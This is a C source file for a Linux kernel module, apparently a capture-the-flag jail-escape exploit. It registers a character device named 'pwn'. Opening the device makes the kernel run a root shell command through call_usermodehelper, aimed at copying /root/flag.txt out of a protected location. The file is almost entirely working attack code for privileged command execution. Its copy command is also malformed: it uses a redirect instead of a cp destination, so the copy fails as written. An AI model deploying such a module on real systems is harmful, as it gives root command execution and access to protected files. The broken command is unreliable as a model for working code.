#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/cdev.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/random.h>
#include <asm/uaccess.h>

static int module_open(struct inode *inode, struct file *file) {
  int ret;
  char userprog[] = "/bin/sh";
  char *argv[] = {"/bin/sh", "-c", "/bin/cp /root/flag.txt > /penjara/flag.txt", NULL};
  char *envp[] = {"HOME=/", "PATH=/sbin:/usr/sbin:/bin:/usr/bin", NULL };
  ret = call_usermodehelper(userprog, argv, envp, UMH_WAIT_EXEC);
  return 0;
}

static struct file_operations module_fops = {
  .open  = module_open,
};

static int __init module_initialize(void) {
  register_chrdev(69, "pwn", &module_fops);
  return 0;
}

static void __exit module_cleanup(void) {
  unregister_chrdev(69, "pwn");
}

module_init(module_initialize);
module_exit(module_cleanup);
